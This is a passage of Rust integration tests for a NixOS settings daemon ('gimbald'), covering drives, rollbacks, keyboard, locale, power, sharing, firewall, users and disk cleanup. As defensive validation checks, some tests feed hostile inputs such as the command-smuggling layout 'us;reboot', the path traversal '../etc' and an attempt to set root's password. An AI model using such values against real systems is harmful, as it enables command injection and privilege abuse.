    assert!(!o.ok);
    assert!(o.message.contains("type its password"), "{}", o.message);
    let o = s.with(async |c| {
        c.add_drive(uuid, "/mnt/Vault", false, "wrong", |_| {})
            .await
            .unwrap()
    });
    assert!(!o.ok);
    assert!(
        o.message
            .starts_with("That password didn't unlock the drive"),
        "{}",
        o.message
    );
    assert!(s.config_file("drives.json").is_none());
    let o = s.with(async |c| {
        c.add_drive(uuid, "/mnt/Vault", false, "right password", |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    assert!(
        o.message.ends_with("Its password is asked for at start."),
        "{}",
        o.message
    );
    assert!(
        o.message.starts_with("Vault is at /mnt/Vault"),
        "the label inside: {}",
        o.message
    );
    let d = s.drives().get(uuid).cloned().unwrap();
    assert!(d.encrypted);
    assert_eq!(d.fs_type, "ext4");
    let calls = s.calls();
    assert!(calls.contains("open"), "{calls}");
    assert!(calls.contains("close gimbal-trial"), "{calls}");
    // Removed: its unlock step is stopped, then the drive closed.
    let o = s.with(async |c| c.remove_drive(uuid, |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    let calls = s.calls();
    assert!(
        calls.contains("fake-systemctl stop systemd-cryptsetup@gimbal\\x2d5f3c2a10.service"),
        "{calls}"
    );
    assert!(
        calls.contains("open ") && calls.contains(" gimbal-5f3c2a10"),
        "unlocked under its own name now: {calls}"
    );
    // The password is in no file gimbald wrote.
    for entry in walk(&s.dir) {
        if let Ok(text) = std::fs::read_to_string(&entry) {
            assert!(!text.contains("right password"), "in {}", entry.display());
        }
    }
}

fn walk(dir: &Path) -> Vec<PathBuf> {
    let mut out = Vec::new();
    if let Ok(rd) = std::fs::read_dir(dir) {
        for e in rd.flatten() {
            let p = e.path();
            if e.file_type().is_ok_and(|t| t.is_dir()) {
                out.extend(walk(&p));
            } else {
                out.push(p);
            }
        }
    }
    out
}

#[test]
fn going_back_puts_drives_json_back() {
    let s = Setup::with_profile("drive-go-back");
    s.disk("AAAA-1111", "ext4", "Data");
    let o = s.with(async |c| {
        c.add_drive("AAAA-1111", "/mnt/Data", false, "", |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    let n = s.generation();
    assert!(n > 1);
    assert!(s.record(n).files.iter().any(|f| f == "drives.json"));
    // Back to before it: gone.
    let o = s.with(async |c| c.go_back(n, |_| {}).await.unwrap());
    assert!(!o.ok, "already in use");
    let o = s.with(async |c| c.apply(|_| {}).await.unwrap());
    assert!(o.ok);
    s.disk("BBBB-2222", "exfat", "Stick");
    let o = s.with(async |c| {
        c.add_drive("BBBB-2222", "/mnt/Stick", false, "", |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    assert_eq!(s.drives().drives.len(), 2);
    let o = s.with(async |c| c.go_back(n, |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert_eq!(s.drives().drives.len(), 1);
    assert!(s.drives().get("BBBB-2222").is_none());
}

// A switch that happened with some units not started keeps the change.

#[test]
fn a_switch_with_failed_units_keeps_the_change_and_says_so() {
    let s = Setup::with_profile("units-fail");
    std::fs::write(s.dir.join("state/units-fail"), "foo.service").unwrap();
    let o = s.with(async |c| {
        c.install_nixpkgs("localsend", "", gm_core::apps::Channel::Stable, |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    assert!(
        o.message.ends_with("Some services didn't start: foo.service. Restarting the computer may fix this; the details are under Details."),
        "{}",
        o.message
    );
    assert!(s.apps().nix("localsend").is_some(), "apps.json kept");
    assert_eq!(s.generation(), 2);
    assert_eq!(
        s.record(2).what,
        vec!["Installed localsend, version 1.18.0, from NixOS.".to_string()],
        "the record has the change, not the warning"
    );
    // A build that fails still changes nothing.
    std::fs::remove_file(s.dir.join("state/units-fail")).unwrap();
    let broken = s.deb("broken", "1.0", "amd64");
    let o = s.with(async |c| c.install_deb(&broken, "", |_| {}).await.unwrap());
    assert!(!o.ok);
    assert!(!s.apps().debs.iter().any(|d| d.id == "broken"));
}

#[test]
fn going_back_to_a_system_with_a_locked_drive_isnt_undone() {
    let s = Setup::with_profile("go-back-locked");
    std::fs::write(
        s.dir.join("config/drives.json"),
        r#"{"version":1,"drives":[{"uuid":"11794ad0-8a98-4692-846e-02e11e7a26fc","fsType":"ext4","mountPoint":"/mnt/Vault","label":"Vault","encrypted":true}]}"#,
    )
    .unwrap();
    let o = s.with(async |c| c.apply(|_| {}).await.unwrap());
    assert!(o.ok);
    let with_vault = s.generation();
    let o = s.with(async |c| {
        c.install_nixpkgs("localsend", "", gm_core::apps::Channel::Stable, |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    let newer = s.generation();
    // The earlier system's switch can't unlock the Vault (nobody answers
    // its password question): status 4, the Vault's unit failed.
    std::fs::write(
        s.dir.join("state/go-back-units-fail"),
        "systemd-cryptsetup@gimbal\\x2d11794ad0.service",
    )
    .unwrap();
    let o = s.with(async |c| c.go_back(with_vault, |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert!(
        o.message.ends_with(
            "Vault is locked: its password wasn't given. Unlock it in Settings → Drives."
        ),
        "{}",
        o.message
    );
    assert!(
        s.generation() > newer,
        "not undone: a new generation is in use"
    );
    assert!(
        s.apps().nix("localsend").is_none(),
        "that system's files are back"
    );
}

// M6: the main keyboard layout.

#[test]
fn set_keyboard_checks_the_name_writes_the_file_and_rebuilds() {
    let s = Setup::with_profile("keyboard");
    let o = s.with(async |c| c.set_keyboard("us", "workman", |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert!(
        o.message.starts_with("Keyboard layout: English (Workman)."),
        "{}",
        o.message
    );
    let f =
        gm_core::keyboard::KeyboardFile::parse(&s.config_file("keyboard.json").unwrap()).unwrap();
    assert_eq!(f, gm_core::keyboard::KeyboardFile::new("us", "workman"));
    assert_eq!(s.rebuild_count(), 1);
    let n = s.generation();
    assert!(s.record(n).files.iter().any(|f| f == "keyboard.json"));
    assert_eq!(s.record(n).what, vec![o.message.clone()]);
    // Not in the list, or not a name at all: refused before anything.
    for (layout, variant) in [("us", "dvorak"), ("xx", ""), ("us;reboot", ""), ("", "")] {
        let o = s.with(async |c| c.set_keyboard(layout, variant, |_| {}).await.unwrap());
        assert!(!o.ok, "{layout} {variant}");
        assert_eq!(
            o.message,
            "That isn't a keyboard layout this computer knows."
        );
    }
    assert_eq!(s.rebuild_count(), 1);
    // A failed rebuild puts the old file back.
    std::fs::write(s.dir.join("state/switch-fails"), "").unwrap();
    let o = s.with(async |c| c.set_keyboard("de", "", |_| {}).await.unwrap());
    assert!(!o.ok);
    assert!(
        o.message
            .starts_with("Couldn't change the keyboard layout to German."),
        "{}",
        o.message
    );
    let f =
        gm_core::keyboard::KeyboardFile::parse(&s.config_file("keyboard.json").unwrap()).unwrap();
    assert_eq!(f.variant, "workman", "put back");
    std::fs::remove_file(s.dir.join("state/switch-fails")).unwrap();
    // German, then back to the Workman system: its file comes back.
    let o = s.with(async |c| c.set_keyboard("de", "nodeadkeys", |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert!(
        s.config_file("keyboard.json")
            .unwrap()
            .contains("nodeadkeys")
    );
    let o = s.with(async |c| c.go_back(n, |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert!(s.config_file("keyboard.json").unwrap().contains("workman"));
}

// M12: the automatic time zone, the language, the formats, the name.

#[test]
fn set_computer_checks_the_json_writes_the_file_and_rebuilds() {
    use gm_core::computer::ComputerFile;
    let s = Setup::with_profile("computer");
    let f = ComputerFile {
        version: 1,
        automatic_time_zone: Some(false),
        language: Some("de_DE.UTF-8".into()),
        formats: Some("en_GB.UTF-8".into()),
        name: Some("den-pc".into()),
    };
    let o = s.with(async |c| c.set_computer(&f.to_json(), |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert_eq!(
        o.message,
        "Time zone picked by hand. Language: German (Germany). Formats: British English (United Kingdom). This computer's name: den-pc. Apps use the new language and formats after the computer restarts."
    );
    assert_eq!(
        ComputerFile::parse(&s.config_file("computer.json").unwrap()).unwrap(),
        f
    );
    assert_eq!(s.rebuild_count(), 1);
    let n = s.generation();
    assert!(s.record(n).files.iter().any(|f| f == "computer.json"));
    assert_eq!(s.record(n).what, vec![o.message.clone()]);
    // The same again: nothing to rebuild.
    let o = s.with(async |c| c.set_computer(&f.to_json(), |_| {}).await.unwrap());
    assert!(o.ok);
    assert_eq!(o.message, "Nothing to change.");
    assert_eq!(s.rebuild_count(), 1);
    // Refused before anything: not JSON, a bad name, a locale glibc
    // doesn't have, a locale in the wrong form.
    for (bad, words) in [
        ("{".to_string(), "That isn't a setting Gimbal knows"),
        (
            f.to_json().replace("den-pc", "Den PC"),
            "That isn't a setting Gimbal knows",
        ),
        (
            f.to_json().replace("de_DE", "xx_YY"),
            "“xx_YY.UTF-8” isn't a language or format this computer has.",
        ),
        (
            f.to_json().replace("en_GB.UTF-8", "en_GB"),
            "That isn't a setting Gimbal knows",
        ),
    ] {
        let o = s.with(async |c| c.set_computer(&bad, |_| {}).await.unwrap());
        assert!(!o.ok, "{bad}");
        assert!(o.message.starts_with(words), "{}", o.message);
    }
    assert_eq!(s.rebuild_count(), 1);
    // Only the name: no logging in again.
    let renamed = ComputerFile {
        name: Some("den-laptop".into()),
        ..f.clone()
    };
    let o = s.with(async |c| c.set_computer(&renamed.to_json(), |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert_eq!(o.message, "This computer's name: den-laptop.");
    // A failed rebuild puts the old file back.
    std::fs::write(s.dir.join("state/switch-fails"), "").unwrap();
    let auto = ComputerFile {
        automatic_time_zone: Some(true),
        ..renamed.clone()
    };
    let o = s.with(async |c| c.set_computer(&auto.to_json(), |_| {}).await.unwrap());
    assert!(!o.ok);
    assert!(
        o.message.starts_with("Couldn't change these settings."),
        "{}",
        o.message
    );
    assert_eq!(
        ComputerFile::parse(&s.config_file("computer.json").unwrap()).unwrap(),
        renamed,
        "put back"
    );
    std::fs::remove_file(s.dir.join("state/switch-fails")).unwrap();
    // Back to the first system: its file comes back.
    let o = s.with(async |c| c.go_back(n, |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert_eq!(
        ComputerFile::parse(&s.config_file("computer.json").unwrap()).unwrap(),
        f
    );
}

// M9: what the lid, the power button and a long sleep do.

#[test]
fn set_power_checks_the_json_writes_the_file_and_rebuilds() {
    use gm_core::power::{KeyAction, LidAction, PowerFile};
    let s = Setup::with_profile("power");
    let f = PowerFile {
        lid: LidAction::Suspend,
        power_key: KeyAction::Menu,
        ..PowerFile::default()
    };
    let o = s.with(async |c| c.set_power(&f.to_json(), |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert_eq!(
        o.message,
        "Power: Closing the lid: Sleep on battery, Sleep, then hibernate when plugged in; the power button: Show the power menu; hibernate after 90 minutes of sleep."
    );
    assert_eq!(
        PowerFile::parse(&s.config_file("power.json").unwrap()).unwrap(),
        f
    );
    assert_eq!(s.rebuild_count(), 1);
    let n = s.generation();
    assert!(s.record(n).files.iter().any(|f| f == "power.json"));
    assert_eq!(s.record(n).what, vec![o.message.clone()]);
    // Not a setting Gimbal knows: refused before anything.
    for bad in [
        "{",
        &f.to_json().replace("90", "45"),
        &f.to_json().replace("\"menu\"", "\"reboot\""),
        &f.to_json().replace("\"version\": 1", "\"version\": 7"),
    ] {
        let o = s.with(async |c| c.set_power(bad, |_| {}).await.unwrap());
        assert!(!o.ok, "{bad}");
        assert!(
            o.message
                .starts_with("That isn't a power setting Gimbal knows"),
            "{}",
            o.message
        );
    }
    assert_eq!(s.rebuild_count(), 1);
    // A failed rebuild puts the old file back.
    std::fs::write(s.dir.join("state/switch-fails"), "").unwrap();
    let other = PowerFile {
        power_key: KeyAction::Ignore,
        ..f.clone()
    };
    let o = s.with(async |c| c.set_power(&other.to_json(), |_| {}).await.unwrap());
    assert!(!o.ok);
    assert!(
        o.message.starts_with("Couldn't change the power settings."),
        "{}",
        o.message
    );
    assert_eq!(
        PowerFile::parse(&s.config_file("power.json").unwrap()).unwrap(),
        f,
        "put back"
    );
    std::fs::remove_file(s.dir.join("state/switch-fails")).unwrap();
    // Another, then back to the first system: its file comes back.
    let o = s.with(async |c| c.set_power(&other.to_json(), |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    let o = s.with(async |c| c.go_back(n, |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert_eq!(
        PowerFile::parse(&s.config_file("power.json").unwrap()).unwrap(),
        f
    );
}

// M21: sharing.

#[test]
fn set_sharing_writes_the_file_rebuilds_and_sets_the_password() {
    use gm_core::sharing::SharingFile;
    let s = Setup::with_profile("sharing");
    // The sharing password needs shared folders on.
    let o = s.with(async |c| {
        c.set_sharing_password("test-share-1", |_| {})
            .await
            .unwrap()
    });
    assert!(!o.ok);
    assert_eq!(o.message, "Turn shared folders on first.");
    let f = SharingFile {
        ssh: Some(false),
        folders: Some(true),
        remote_desktop: None,
    };
    let o = s.with(async |c| c.set_sharing(&f.to_json(), |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert_eq!(o.message, "Sharing: Remote login off, shared folders on.");
    assert_eq!(
        SharingFile::parse(&s.config_file("sharing.json").unwrap()).unwrap(),
        f
    );
    assert_eq!(s.rebuild_count(), 1);
    let n = s.generation();
    assert!(s.record(n).files.iter().any(|f| f == "sharing.json"));
    // Not a setting Gimbal knows: refused before anything.
    for bad in ["{", "{\"ssh\": \"yes\"}", "{\"telnet\": true}"] {
        let o = s.with(async |c| c.set_sharing(bad, |_| {}).await.unwrap());
        assert!(!o.ok, "{bad}");
        assert!(
            o.message
                .starts_with("That isn't a sharing setting Gimbal knows"),
            "{}",
            o.message
        );
    }
    assert_eq!(s.rebuild_count(), 1);
    // The password reaches smbpasswd on standard input, for the caller only,
    // with no rebuild and no new system.
    let o = s.with(async |c| {
        c.set_sharing_password("test-share-1\n", |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    assert_eq!(o.message, "Your sharing password is set.");
    let me = String::from_utf8(
        std::process::Command::new("id")
            .arg("-un")
            .output()
            .unwrap()
            .stdout,
    )
    .unwrap();
    assert_eq!(
        std::fs::read_to_string(s.dir.join("state/smbpasswd")).unwrap(),
        format!("args: -s -a {}\ntest-share-1\ntest-share-1\n", me.trim())
    );
    assert_eq!(s.rebuild_count(), 1);
    assert_eq!(s.generation(), n);
    assert!(!s.record(n).what.join(" ").contains("test-share-1"));
    for (bad, words) in [
        ("", "The sharing password is empty."),
        (
            "a\tb",
            "The sharing password can't have line breaks or be over 128 characters.",
        ),
    ] {
        let o = s.with(async |c| c.set_sharing_password(bad, |_| {}).await.unwrap());
        assert!(!o.ok);
        assert_eq!(o.message, words);
    }
    // A failed rebuild puts the old file back.
    std::fs::write(s.dir.join("state/switch-fails"), "").unwrap();
    let other = SharingFile {
        remote_desktop: Some(true),
        ..f.clone()
    };
    let o = s.with(async |c| c.set_sharing(&other.to_json(), |_| {}).await.unwrap());
    assert!(!o.ok);
    assert!(
        o.message.starts_with("Couldn't change sharing."),
        "{}",
        o.message
    );
    assert_eq!(
        SharingFile::parse(&s.config_file("sharing.json").unwrap()).unwrap(),
        f,
        "put back"
    );
}

// M26: the firewall's openings.

#[test]
fn set_firewall_writes_the_file_rebuilds_and_undoes() {
    use gm_core::firewall::{FirewallFile, Opening, Where, preset};
    let s = Setup::with_profile("firewall");
    let f = FirewallFile {
        version: 1,
        openings: vec![
            preset("kde-connect").unwrap().opening(Where::Home),
            Opening {
                name: "Web".into(),
                preset: None,
                tcp: vec![[8080, 8080]],
                udp: vec![],
                place: Where::Everywhere,
            },
        ],
    };
    let o = s.with(async |c| c.set_firewall(&f.to_json(), |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert_eq!(
        o.message,
        "Firewall: KDE Connect (home networks only), Web (every network)."
    );
    assert_eq!(
        FirewallFile::parse(&s.config_file("firewall.json").unwrap()).unwrap(),
        f
    );
    assert_eq!(s.rebuild_count(), 1);
    let n = s.generation();
    assert!(s.record(n).files.iter().any(|f| f == "firewall.json"));
    // M27: the boot menu names that system with the job's words.
    let menu = std::fs::read_to_string(s.dir.join("limine.conf")).unwrap();
    assert!(menu.contains("/+Earlier systems\n"), "{menu}");
    let title = menu
        .lines()
        .skip_while(|l| *l != "/+Earlier systems")
        .find(|l| l.starts_with("//") && l.contains("Firewall"))
        .unwrap_or_else(|| panic!("{menu}"));
    assert!(title.contains(" · Firewall: KDE Connect (home"), "{title}");
    assert!(
        title.trim_start_matches('/').chars().count() <= 60,
        "{title}"
    );
    assert!(
        menu.contains(&format!("comment: System {n} · Linux 7.3.6")),
        "{menu}"
    );
    assert!(
        menu.contains("//Generation") || !menu.contains("Generation 4"),
        "{menu}"
    );
    // The same again: nothing to do.
    let o = s.with(async |c| c.set_firewall(&f.to_json(), |_| {}).await.unwrap());
    assert!(o.ok);
    assert_eq!(o.message, "Nothing to change.");
    assert_eq!(s.rebuild_count(), 1);
    // Not a setting Gimbal knows: refused before anything.
    for bad in [
        "{",
        r#"{"version":1,"openings":[{"name":"x","tcp":[[0,10]]}]}"#,
        r#"{"version":1,"openings":[{"name":"x","tcp":[[1,5000]]}]}"#,
        r#"{"version":1,"openings":[{"name":"x","tcp":[[22,22]],"where":"work"}]}"#,
    ] {
        let o = s.with(async |c| c.set_firewall(bad, |_| {}).await.unwrap());
        assert!(!o.ok, "{bad}");
        assert!(
            o.message
                .starts_with("That isn't a firewall setting Gimbal knows"),
            "{}",
            o.message
        );
    }
    assert_eq!(s.rebuild_count(), 1);
    // A failed rebuild puts the old file back.
    std::fs::write(s.dir.join("state/switch-fails"), "").unwrap();
    let other = FirewallFile {
        version: 1,
        openings: vec![],
    };
    let o = s.with(async |c| c.set_firewall(&other.to_json(), |_| {}).await.unwrap());
    assert!(!o.ok);
    assert!(
        o.message.starts_with("Couldn't change the firewall."),
        "{}",
        o.message
    );
    assert_eq!(
        FirewallFile::parse(&s.config_file("firewall.json").unwrap()).unwrap(),
        f,
        "put back"
    );
}

// M28: the gaming switches.

#[test]
fn set_gaming_writes_the_file_rebuilds_and_undoes() {
    use gm_core::graphics::GamingFile;
    let s = Setup::with_profile("gaming");
    let f = GamingFile {
        version: 1,
        gamemode: true,
        overlay: true,
        ..GamingFile::default()
    };
    let o = s.with(async |c| c.set_gaming(&f.to_json(), |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert_eq!(
        o.message,
        "GameMode on, the frame rate overlay in Steam games on."
    );
    assert_eq!(
        GamingFile::parse(&s.config_file("gaming.json").unwrap()).unwrap(),
        f
    );
    assert_eq!(s.rebuild_count(), 1);
    let n = s.generation();
    assert!(s.record(n).files.iter().any(|f| f == "gaming.json"));
    let o = s.with(async |c| c.set_gaming(&f.to_json(), |_| {}).await.unwrap());
    assert_eq!(o.message, "Nothing to change.");
    assert_eq!(s.rebuild_count(), 1);
    for bad in [
        "{",
        r#"{"version":2}"#,
        r#"{"version":1,"cheats":true}"#,
        r#"{"version":1,"gamemode":"yes"}"#,
    ] {
        let o = s.with(async |c| c.set_gaming(bad, |_| {}).await.unwrap());
        assert!(!o.ok, "{bad}");
        assert!(
            o.message
                .starts_with("That isn't a gaming setting Gimbal knows"),
            "{}",
            o.message
        );
    }
    assert_eq!(s.rebuild_count(), 1);
    std::fs::write(s.dir.join("state/switch-fails"), "").unwrap();
    let other = GamingFile {
        version: 1,
        ..GamingFile::default()
    };
    let o = s.with(async |c| c.set_gaming(&other.to_json(), |_| {}).await.unwrap());
    assert!(!o.ok);
    assert!(
        o.message
            .starts_with("Couldn't change the gaming settings."),
        "{}",
        o.message
    );
    assert_eq!(
        GamingFile::parse(&s.config_file("gaming.json").unwrap()).unwrap(),
        f,
        "put back"
    );
}

// A switch that ended with an error after the new system was in place
// (M28's VM: root's user manager going away): the change is kept, and the
// message says so; an error before that still puts the file back.

#[test]
fn a_switch_that_failed_after_activating_keeps_the_change() {
    use gm_core::graphics::GamingFile;
    let s = Setup::with_profile("rough-switch");
    std::fs::write(s.dir.join("state/activation-partial"), "").unwrap();
    let on = GamingFile {
        version: 1,
        gamemode: true,
        ..GamingFile::default()
    };
    let o = s.with(async |c| c.set_gaming(&on.to_json(), |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert!(o.message.starts_with("GameMode on."), "{}", o.message);
    assert!(
        o.message.ends_with(gm_core::switch::ROUGH_SWITCH),
        "{}",
        o.message
    );
    assert_eq!(
        GamingFile::parse(&s.config_file("gaming.json").unwrap()).unwrap(),
        on
    );
    let n = s.generation();
    assert!(s.record(n).files.iter().any(|f| f == "gaming.json"));
    // The log names a system the profile doesn't point at: undone as before.
    std::fs::remove_file(s.dir.join("state/activation-partial")).unwrap();
    std::fs::write(s.dir.join("state/activation-elsewhere"), "").unwrap();
    let off = GamingFile {
        version: 1,
        ..GamingFile::default()
    };
    let o = s.with(async |c| c.set_gaming(&off.to_json(), |_| {}).await.unwrap());
    assert!(!o.ok, "{}", o.message);
    assert_eq!(
        GamingFile::parse(&s.config_file("gaming.json").unwrap()).unwrap(),
        on,
        "put back"
    );
}

// M11: people, your name, automatic login.

#[test]
fn set_users_adds_people_sets_passwords_and_removes_them() {
    use gm_core::users::{Person, UsersFile};
    let s = Setup::with_profile("users");
    let ada = Person {
        username: "ada".into(),
        name: "Ada Test".into(),
        admin: false,
    };
    let f = UsersFile {
        version: 1,
        name: Some("Kyle C".into()),
        people: vec![ada.clone()],
        autologin: None,
    };
    let o = s.with(async |c| {
        c.set_users(
            &f.to_json(),
            "ada:test-pass-1\n",
            &[],
            &["ada".into()],
            |_| {},
        )
        .await
        .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    assert_eq!(
        o.message,
        "Your name: Kyle C. Added Ada Test (standard). Set a password for ada. ada chooses a new password at the next login."
    );
    assert_eq!(
        UsersFile::parse(&s.config_file("users.json").unwrap()).unwrap(),
        f
    );
    // The password went to chpasswd on standard input, and nowhere else.
    let chpasswd = std::fs::read_to_string(s.dir.join("state/chpasswd")).unwrap();
    assert_eq!(chpasswd, "ada:test-pass-1\n");
    assert!(!s.config_file("users.json").unwrap().contains("test-pass-1"));
    let n = s.generation();
    let r = s.record(n);
    assert!(r.files.iter().any(|f| f == "users.json"));
    assert!(!r.what.join(" ").contains("test-pass-1"));
    assert_eq!(
        std::fs::read_to_string(s.dir.join("state/chage")).unwrap(),
        "-d 0 ada\n"
    );
    assert_eq!(s.rebuild_count(), 1);
    // Refusals before anything: bad names, an account that exists already,
    // a password for someone else, removing someone logged in.
    let bad = |f: &UsersFile, pw: &str, del: &[String]| {
        let j = f.to_json();
        s.with(async |c| c.set_users(&j, pw, del, &[], |_| {}).await.unwrap())
    };
    let mut x = f.clone();
    x.people.push(Person {
        username: "Root".into(),
        name: "R".into(),
        admin: true,
    });
    assert!(bad(&x, "", &[]).message.contains("can't be a username"));
    let mut x = f.clone();
    x.people.push(Person {
        username: "bob".into(),
        name: "Bob".into(),
        admin: false,
    });
    assert_eq!(
        bad(&x, "", &[]).message,
        "“bob” is already an account on this computer."
    );
    assert!(
        bad(&f, "root:x\n", &[])
            .message
            .contains("isn't someone whose password")
    );
    std::fs::write(s.dir.join("state/logged-in"), "1001 ada\n").unwrap();
    let none = UsersFile {
        people: vec![],
        ..f.clone()
    };
    assert_eq!(
        bad(&none, "", &[]).message,
        "ada is logged in now. They need to log out first."
    );
    std::fs::remove_file(s.dir.join("state/logged-in")).unwrap();
    assert!(
        bad(&f, "", &["ada".into()])
            .message
            .contains("only be deleted when")
    );
    assert_eq!(s.rebuild_count(), 1);
    // Ada made an administrator; then removed with her files deleted.
    let admin = UsersFile {
        people: vec![Person {
            admin: true,
            ..ada.clone()
        }],
        ..f.clone()
    };
    let o = s.with(async |c| {
        c.set_users(&admin.to_json(), "", &[], &[], |_| {})
            .await
            .unwrap()
    });
    assert_eq!(o.message, "Ada Test is now administrator.");
    std::fs::create_dir_all(s.dir.join("home/ada/Documents")).unwrap();
    let o = s.with(async |c| {
        c.set_users(&none.to_json(), "", &["ada".into()], &[], |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    assert_eq!(o.message, "Removed Ada Test. Deleted ada's files.");
    assert!(!s.dir.join("home/ada").exists());
    // A failed rebuild puts the old file back.
    std::fs::write(s.dir.join("state/switch-fails"), "").unwrap();
    let auto = UsersFile {
        autologin: Some("kyle".into()),
        ..none.clone()
    };
    let o = s.with(async |c| {
        c.set_users(&auto.to_json(), "", &[], &[], |_| {})
            .await
            .unwrap()
    });
    assert!(!o.ok);
    assert!(
        o.message
            .starts_with("Couldn't change the people on this computer.")
    );
    assert_eq!(
        UsersFile::parse(&s.config_file("users.json").unwrap()).unwrap(),
        none
    );
    std::fs::remove_file(s.dir.join("state/switch-fails")).unwrap();
    // A reset password alone: no rebuild.
    let before = s.rebuild_count();
    let o = s.with(async |c| {
        c.set_users(&none.to_json(), "kyle:test-pass-2\n", &[], &[], |_| {})
            .await
            .unwrap()
    });
    assert_eq!(o.message, "Set a password for kyle.");
    assert_eq!(s.rebuild_count(), before);
}

// M16: freeing space.

impl Setup {
    /// `n` more generations (2..=n+1), each its own fake system, made a day
    /// apart in the links' names only; the profile points at the newest.
    fn more_generations(&self, n: u32) {
        let profiles = self.dir.join("profiles");
        for g in 2..=n + 1 {
            let sys = self.dir.join(format!("state/systems/{g:04}-gimbal-system"));
            assert!(
                Command::new(fixture("fake-system"))
                    .arg(&sys)
                    .arg("linux-1")
                    .status()
                    .unwrap()
                    .success()
            );
            std::os::unix::fs::symlink(&sys, profiles.join(format!("system-{g}-link"))).unwrap();
        }
        let _ = std::fs::remove_file(profiles.join("system"));
        std::os::unix::fs::symlink(format!("system-{}-link", n + 1), profiles.join("system"))
            .unwrap();
    }

    fn numbers(&self) -> Vec<u32> {
        gm_core::generations::list(&self.profile())
            .iter()
            .map(|g| g.number)
            .collect()
    }
}

#[test]
fn removing_earlier_systems_keeps_the_newest_the_one_in_use_and_the_booted_one() {
    let s = Setup::with_profile("remove-systems");
    s.more_generations(19);
    assert_eq!(s.numbers().len(), 20);
    // A record of a generation that goes, and of one that stays.
    for n in [5u32, 18] {
        let dir = s.dir.join(format!("state/generations/{n}"));
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(
            dir.join("record.json"),
            format!(r#"{{"version":1,"generation":{n},"time":1,"system":"x","what":["x"]}}"#),
        )
        .unwrap();
        std::fs::create_dir_all(s.dir.join(format!("gcroots/generations/{n}"))).unwrap();
    }
    let o = s.with(async |c| c.remove_systems(12, |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert_eq!(o.message, "Removed 7 earlier systems. Freed 1.6 GB.");
    // 1 is the booted one (the computer started it): kept with 9..=20.
    assert_eq!(
        s.numbers(),
        [1].into_iter().chain(9..=20).collect::<Vec<_>>()
    );
    assert_eq!(s.generation(), 20);
    // One nix-env call; History's record and roots of 5 went, 18's stayed.
    let calls = std::fs::read_to_string(s.dir.join("state/nix-env-calls")).unwrap();
    assert_eq!(calls.lines().count(), 1, "{calls}");
    assert!(
        calls.contains("--delete-generations 8 7 6 5 4 3 2"),
        "{calls}"
    );
    assert!(!s.dir.join("state/generations/5").exists());
    assert!(!s.dir.join("gcroots/generations/5").exists());
    assert!(s.dir.join("state/generations/18").exists());
    // The boot menu was written once, from the system in use; then a GC.
    let switches = std::fs::read_to_string(s.dir.join("state/switches")).unwrap();
    assert_eq!(switches.lines().count(), 1, "{switches}");
    assert!(
        switches.contains("0020-gimbal-system/bin/switch-to-configuration boot"),
        "{switches}"
    );
    assert_eq!(
        std::fs::read_to_string(s.dir.join("state/gc")).unwrap(),
        "gc\n"
    );
    // Nothing more to remove at 12.
    let o = s.with(async |c| c.remove_systems(12, |_| {}).await.unwrap());
    assert!(o.ok);
    assert_eq!(o.message, "There were no earlier systems to remove.");
    // Keeping 3: the one in use (20), 19, 18, and the booted 1.
    let o = s.with(async |c| c.remove_systems(3, |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert_eq!(s.numbers(), vec![1, 18, 19, 20]);
}

#[test]
fn collecting_garbage_reports_what_it_freed() {
    let s = Setup::new("gc");
    let mut lines = Vec::new();
    let o = s.with(async |c| {
        c.collect_garbage(|e| {
            if let gm_system::Event::Log(l) = e {
                lines.push(l)
            }
        })
        .await
        .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    assert_eq!(o.message, "Freed 1.6 GB.");
    // The paths aren't logged one by one; their count is.
    assert!(
        !lines.iter().any(|l| l.starts_with("deleting '")),
        "{lines:?}"
    );
    assert!(
        lines.iter().any(|l| l == "2 store paths deleted"),
        "{lines:?}"
    );
}

#[test]
fn freeing_snapshots_runs_the_tool_and_says_what_it_said() {
    let s = Setup::new("free-snapshots");
    let o = s.with(async |c| c.free_snapshots("models", |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert_eq!(
        o.message,
        "Deleted 1 snapshot. Snapshots now use 1.0 GB (was 12.0 GB)."
    );
    assert_eq!(
        std::fs::read_to_string(s.dir.join("state/snapshot-calls")).unwrap(),
        "free models --yes\n"
    );
    // The tool's refusal, in its words; ".." never reaches it.
    let o = s.with(async |c| c.free_snapshots("outside", |_| {}).await.unwrap());
    assert!(!o.ok);
    assert_eq!(o.message, "outside isn't inside your home folder.");
    let o = s.with(async |c| c.free_snapshots("../etc", |_| {}).await.unwrap());
    assert!(!o.ok);
    assert_eq!(o.message, "That folder can't be freed.");
    assert_eq!(
        std::fs::read_to_string(s.dir.join("state/snapshot-calls"))
            .unwrap()
            .lines()
            .count(),
        2
    );
}

// M24: export & restore.

